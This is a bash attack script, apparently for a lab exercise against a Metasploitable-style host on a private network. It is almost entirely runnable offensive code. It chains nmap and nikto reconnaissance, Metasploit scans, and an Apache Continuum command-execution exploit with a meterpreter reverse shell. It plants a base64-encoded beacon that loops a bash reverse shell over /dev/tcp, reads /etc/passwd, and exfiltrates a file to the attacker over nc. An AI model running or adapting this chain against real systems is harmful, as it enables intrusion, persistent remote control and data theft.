#!/bin/bash
# Kali: Part 4, a six stage attack chain against the target with a custom C2 channel and an exfiltration step.
# Stages 4.4 to 4.7 run inside one Metasploit console so that the session opened by the foothold is still there
# for the post-exploitation, the beacon and the exfiltration. The session the Continuum module returns is a
# command shell, so the helper scripts are written on the target with base64 and run with /bin/bash.
set -u
T=192.168.56.20
L=192.168.56.10
D=/tmp/p4
mkdir -p $D; rm -f $D/*.log $D/*.rc

echo "=== 4.1 reconnaissance ==="
nmap -sS -Pn -T4 --min-rate 800 -p- $T -oN /tmp/p4-nmap.txt > /dev/null 2>&1
echo "open ports found: $(grep -cE '^[0-9]+/tcp +open' /tmp/p4-nmap.txt)"
grep -E '^[0-9]+/tcp +open' /tmp/p4-nmap.txt | head -20

echo "=== 4.2 web enumeration ==="
timeout 300 nikto -h http://$T/ -nointeractive -o /tmp/p4-nikto.txt > /tmp/p4-nikto-run.log 2>&1
echo "nikto rc=$?"
echo "nikto findings: $(grep -cE '^\+ ' /tmp/p4-nikto.txt 2>/dev/null || echo 0)"
grep -E '^\+ ' /tmp/p4-nikto.txt 2>/dev/null | head -12

echo "=== 4.3 vulnerability scan with auxiliary modules ==="
cat > $D/scan.rc <<'RC'
setg RHOSTS 192.168.56.20
use auxiliary/scanner/portscan/tcp
set PORTS 21,22,80,445,8080
run
use auxiliary/scanner/smb/smb_version
run
use auxiliary/scanner/http/http_version
set RPORT 80
run
use auxiliary/scanner/ssh/ssh_version
run
exit -y
RC
timeout 300 msfconsole -q -n -r $D/scan.rc </dev/null > $D/scan.log 2>&1
grep -E '\[\+\]|Host|SMB|HTTP|SSH|open' $D/scan.log | head -25

# helper scripts the foothold plants on the target, carried as base64 so one shell line is enough
cat > $D/beacon.sh <<'BS'
echo MS3LAB-EXFIL > /tmp/ms3lab-exfil.bin
head -c 180000 /dev/urandom >> /tmp/ms3lab-exfil.bin
( while true; do bash -i >& /dev/tcp/192.168.56.10/4445 0>&1; sleep 30; done ) >/dev/null 2>&1 &
exit 0
BS
cat > $D/exfil.sh <<'BS'
cat /tmp/ms3lab-exfil.bin | nc 192.168.56.10 9001
exit 0
BS
B64B=$(base64 -w0 $D/beacon.sh)
B64E=$(base64 -w0 $D/exfil.sh)

echo "=== 4.4 to 4.7 foothold, post exploitation, C2 and exfiltration in one console ==="
( timeout 340 nc -lvnp 4445 > /tmp/p4-beacon.txt 2>/tmp/p4-beacon.err ) &
NCPID=$!
( timeout 280 nc -lvnp 9001 > /tmp/p4-exfil-received.bin 2>/tmp/p4-exfil.err ) &
XPID=$!
sleep 3

cat > $D/chain.rc <<'RC'
setg RHOSTS 192.168.56.20
setg LHOST 192.168.56.10
use exploit/linux/http/apache_continuum_cmd_exec
set RPORT 8080
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LPORT 4446
set ExitOnSession false
exploit -z
sleep 45
sessions -l
sessions -i 1 -c "id; hostname; uname -a; pwd; ls /home; head -3 /etc/passwd; ls -ld /var/www/html"
sessions -i 1 -c "echo @B64B@ | base64 -d > /tmp/beacon.sh; chmod +x /tmp/beacon.sh; nohup /bin/bash /tmp/beacon.sh >/dev/null 2>&1 &"
sleep 75
sessions -i 1 -c "ls -l /tmp/ms3lab-exfil.bin; head -c 40 /tmp/ms3lab-exfil.bin | strings | head -2"
sessions -i 1 -c "echo @B64E@ | base64 -d > /tmp/exfil.sh; chmod +x /tmp/exfil.sh; /bin/bash /tmp/exfil.sh"
sleep 45
sessions -l
exit -y
RC
sed -i "s|@B64B@|$B64B|; s|@B64E@|$B64E|" $D/chain.rc

timeout 460 msfconsole -q -n -r $D/chain.rc </dev/null > $D/chain.log 2>&1
grep -E 'session [0-9]+ opened|uid=|Linux |/home|root:|ms3lab-exfil|total ' $D/chain.log | head -30
echo "foothold sessions: $(grep -cE 'session [0-9]+ opened' $D/chain.log)"
sleep 20
kill $NCPID $XPID 2>/dev/null
echo "beacon connections observed on the attacker: $(grep -c 'Connection received' /tmp/p4-beacon.err 2>/dev/null || echo 0)"
echo "beacon bytes on the attacker: $(wc -c < /tmp/p4-beacon.txt 2>/dev/null || echo 0)"
echo "exfil bytes received on the attacker: $(wc -c < /tmp/p4-exfil-received.bin 2>/dev/null || echo 0)"
head -c 40 /tmp/p4-exfil-received.bin 2>/dev/null | strings | head -2
echo "=== END PART 4 ==="
